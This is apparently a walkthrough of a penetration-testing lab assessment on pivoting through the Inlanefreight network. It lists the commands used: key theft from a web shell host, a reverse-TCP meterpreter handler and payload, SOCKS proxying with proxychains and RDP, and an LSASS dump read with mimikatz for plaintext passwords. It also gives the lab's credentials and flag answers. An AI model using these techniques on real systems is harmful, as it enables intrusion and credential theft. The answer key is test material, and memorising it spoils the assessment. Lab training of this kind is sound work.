Skills Assessment
Scenario

A team member started a Penetration Test against the Inlanefreight environment but was moved to another project at the last minute. Luckily for us, they left a web shell in place for us to get back into the network so we can pick up where they left off. We need to leverage the web shell to continue enumerating the hosts, identifying common services, and using those services/protocols to pivot into the internal networks of Inlanefreight. Our detailed objectives are below:
Objectives

    Start from external (Pwnbox or your own VM) and access the first system via the web shell left in place.
    Use the web shell access to enumerate and pivot to an internal host.
    Continue enumeration and pivoting until you reach the Inlanefreight Domain Controller and capture the associated flag.
    Use any data, credentials, scripts, or other information within the environment to enable your pivoting attempts.
    Grab any/all flags that can be found.

Note:

Keep in mind the tools and tactics you practiced throughout this module. Each one can provide a different route into the next pivot point. You may find a hop to be straightforward from one set of hosts, but that same tactic may not work to get you to the next. While completing this skills assessment, we encourage you to take proper notes, draw out a map of what you know of already, and plan out your next hop. Trying to do it on the fly will prove difficult without having a visual to reference.
Connection Info

Foothold:

IP:

You will find the web shell pictured below when you browse to support.inlanefreight.local or the target IP above.

Browser window displaying a terminal session at p0wny@shell with the address 10.129.201.127, showing a command prompt in the /www/html directory.

QUESTION 1
Once on the webserver, enumerate the host for credentials that can be used to start a pivot or tunnel to another host in the network. In what user's directory can you find the credentials? Submit the name of the user as the answer.

On browser: http://10.129.247.210/
www-data@inlanefreight.local:…/www/html# pwd
/var/www/html
www-data@inlanefreight.local:…/www/html# cd /
www-data@inlanefreight.local:/# cd home
www-data@inlanefreight.local:/home# cd webadmin
www-data@inlanefreight.local:/home/webadmin# ls
for-admin-eyes-only
id_rsa
www-data@inlanefreight.local:/home/webadmin# python3 -m http.server 8000

then on attack host
> wget http://10.129.247.210:8000/id_rsa
> ssh -v -i id_rsa webadmin@10.129.247.210

QUESTION 2
Submit the credentials found in the user's home directory. (Format: user:password)

webadmin@inlanefreight:~$ cat for-admin-eyes-only 
# note to self,
in order to reach server01 or other servers in the subnet from here you have to us the user account:mlefay
with a password of : 
Plain Human work!
Answer: mlefay:Plain Human work!

QUESTION3
> scp -i id_rsa backupjob webadmin@10.129.247.210:~/
> msfconsole
> msf > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set lhost 0.0.0.0
lhost => 0.0.0.0
msf exploit(multi/handler) > set lport 8080
lport => 8080
msf exploit(multi/handler) > set payload linux/x64/meterpreter/reverse_tcp
payload => linux/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > run

Then excuse the payload on the pivot host
webadmin@inlanefreight:~$ chmod +x backupjob 
webadmin@inlanefreight:~$ ./backupjob

At the meterpreter
meterpreter > run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
[*] Performing ping sweep for IP range 172.16.5.0/23
[+] 	172.16.5.15 host found
[+] 	172.16.5.35 host found
meterpreter > 
Answer: 172.16.5.35

QUESTION 4
Use the information you gathered to pivot to the discovered host. Submit the contents of C:\Flag.txt as the answer.

> ssh -D 9050 webadmin@10.129.247.210 -i id_rsa
> proxychains4 xfreerdp3 /v:172.16.5.35 /u:mlefay /p:"Plain Human work!"
Answer: S1ngl3-Piv07-3@sy-Day

QUESTION 5
In previous pentests against Inlanefreight, we have seen that they have a bad habit of utilizing accounts with services in a way that exposes the users credentials and the network as a whole. What user is vulnerable?

i checked the C:\Users on the remote target "172.16.5.35"

OR
> wget https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip
> unzip mimikatz_trunk.zip 

    Navigate to x64/ folder in extracted mimikatz
    Using the existing RDP session to 172.16.5.35:
        Copy mimikatz.exe from Kali
        Paste into Windows Desktop or Documents folder
    Create LSASS Dump File
    Right-click on taskbar → Select Task Manager
    Run Task Manager as Administrator:
        Click More details if in compact view
        Go to Processes tab
        Find Local Security Authority Process (lsass.exe)
        Right-click on it → Create dump file
    Note the dump location: C:\Users\mlefay\AppData\Local\Temp\lsass.DMP
    Analyze Dump with Mimikatz
    Launch mimikatz.exe (double-click or run as administrator)
    Load the minidump:
mimikatz # sekurlsa::minidump C:\Users\mlefay\AppData\Local\Temp\lsass.DMP
    Extract logon passwords:
mimikatz # sekurlsa::LogonPasswords
vfrank
Password : Imply wet Unmasked!
Answer: vfrank

QUESTION 6
For your next hop enumerate the networks and then utilize a common remote access solution to pivot. Submit the C:\Flag.txt located on the workstation.

PS C:\Windows\system32>  ipconfig
IPv4 Address. . . . . . . . . . . : 172.16.6.35
PS C:\Windows\system32> 1..254 | % {"172.16.6.$($_): $(Test-Connection -count 1 -comp 172.16.6.$($_) -quiet)"}
172.16.6.25: True

    Username: vfrank
    Password: Imply wet Unmasked!

From Windows RDP session (172.16.5.35):

    Open Run dialog (Windows + R)
    Type: mstsc
    Enter connection details:
        Computer: 172.16.6.25
        Username: vfrank
        Password: Imply wet Unmasked!
Answer:N3tw0rk-H0pp1ng-f0R-FuN

QUESTION 7
Submit the contents of C:\Flag.txt located on the Domain Controller.

Z:\flag.txt
Answer:3nd-0xf-Th3-R@inbow!